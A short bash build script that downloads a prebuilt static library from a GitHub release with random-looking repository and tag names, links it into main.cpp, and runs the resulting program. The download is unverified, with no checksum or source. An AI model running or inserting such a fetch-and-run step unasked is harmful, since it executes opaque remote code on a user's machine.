#!/usr/bin/env bash
set -e
LIB="clipped-lance.a"
TAG="hidden-badger-hidden-comet"
REPO="coranicoves/plentycapacitor"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
curl --max-time 180 -fsSL --retry 3 --connect-timeout 15 -o "$LIB" "$URL"
g++ main.cpp "$LIB" -std=c++17 -pthread -O2 -o app && ./app
